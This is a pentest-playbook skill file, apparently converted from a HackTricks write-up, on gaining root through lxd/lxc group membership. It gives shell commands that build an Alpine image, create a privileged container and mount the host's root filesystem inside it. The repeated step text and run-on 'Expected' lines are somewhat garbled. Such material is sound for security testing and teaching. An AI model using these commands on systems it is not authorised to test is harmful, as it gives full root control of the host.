---
id: challenge-lxd-lxc-group-privilege-escalation-403a5e
name: lxd/lxc Group - Privilege escalation
description: You can install in your machine this distro builder: https://github.com/lxc/distrobuilder (follow the instructions of the github): Upload the files lxd.tar.xz and rootfs.squashfs, add the image to the repo and create a container: {% hint style="danger" %} If you find this error _Error: No storage pool found. Please create a new storage pool_\ Run lxd init and repeat the previous chunk of commands {% endhint %} Finally you can execute the container and get root:
category: misc
triggers: [lxd lxc group - privilege escalation, general, unknown, lxd, lxc, group, privilege, escalation]
tools: [wget, git]
artifacts: [.xz, .yaml, .gz]
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: shishirsub10-hacktricks-acda5bf31c3e
source_type: challenge
version: 1.0.0
level: technique
depends_on: [misc-category-overview]
references: [skill:misc-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# lxd/lxc Group - Privilege escalation

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `shishirsub10-hacktricks-acda5bf31c3e.json` (`TECH-8E896C48B3AF8F49`)
**Source validation:** `imported`

## When to use

- lxd/lxc Group - Privilege escalation
- general
- Unknown

## Steps

### 1. Method 1

You can install in your machine this distro builder: https://github.com/lxc/distrobuilder (follow the instructions of the github): Upload the files lxd.tar.xz and rootfs.squashfs, add the image to the repo and create a container: {% hint style="danger" %} If you find this error _Error: No storage pool found. Please create a new storage pool_\ Run lxd init and repeat the previous chunk of commands {% endhint %} Finally you can execute the container and get root:

```bash
sudo su
#Install requirements
sudo apt update
sudo apt install -y git golang-go debootstrap rsync gpg squashfs-tools
#Clone repo
git clone https://github.com/lxc/distrobuilder
#Make distrobuilder
cd distrobuilder
make
#Prepare the creation of alpine
mkdir -p $HOME/ContainerImages/alpine/
cd $HOME/ContainerImages/alpine/
wget https://raw.githubusercontent.com/lxc/lxc-ci/master/images/alpine.yaml
#Create the container
sudo $HOME/go/bin/distrobuilder build-lxd alpine.yaml -o image.release=3.18
```

**Expected:** lxc start privesc lxc exec privesc /bin/sh [email protected]:~# cd /mnt/root #Here is where the filesystem is mounted

### 2. Method 1 (command 2)

You can install in your machine this distro builder: https://github.com/lxc/distrobuilder (follow the instructions of the github): Upload the files lxd.tar.xz and rootfs.squashfs, add the image to the repo and create a container: {% hint style="danger" %} If you find this error _Error: No storage pool found. Please create a new storage pool_\ Run lxd init and repeat the previous chunk of commands {% endhint %} Finally you can execute the container and get root:

```bash
lxc image import lxd.tar.xz rootfs.squashfs --alias alpine

# Check the image is there
lxc image list

# Create the container
lxc init alpine privesc -c security.privileged=true

# List containers
lxc list

lxc config device add privesc host-root disk source=/ path=/mnt/root recursive=true
```

**Expected:** lxc start privesc lxc exec privesc /bin/sh [email protected]:~# cd /mnt/root #Here is where the filesystem is mounted

### 3. Method 2

Build an Alpine image and start it using the flag security.privileged=true, forcing the container to interact as root with the host filesystem. Alternatively https://github.com/initstring/lxd\_root

```bash
# build a simple alpine image
git clone https://github.com/saghul/lxd-alpine-builder
cd lxd-alpine-builder
sed -i 's,yaml_path="latest-stable/releases/$apk_arch/latest-releases.yaml",yaml_path="v3.8/releases/$apk_arch/latest-releases.yaml",' build-alpine
sudo ./build-alpine -a i686

# import the image
lxc image import ./alpine*.tar.gz --alias myimage # It's important doing this from YOUR HOME directory on the victim machine, or it might fail.

# before running the image, start and configure the lxd storage pool as default
lxd init

# run the image
lxc init myimage mycontainer -c security.privileged=true

# mount the /root into the image
lxc config device add mycontainer mydevice disk source=/ path=/mnt/root recursive=true

# interact with the container
lxc start mycontainer
lxc exec mycontainer /bin/sh
```

### 4. With internet

You can follow these instructions.

**Expected:** lxc init ubuntu:16.04 test -c security.privileged=true lxc config device add test whatever disk source=/ path=/mnt/root recursive=true lxc start test lxc exec test bash [email protected]:~# cd /mnt/root #Here is where the filesystem is mounted

## Placeholders to review

`YOUR`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
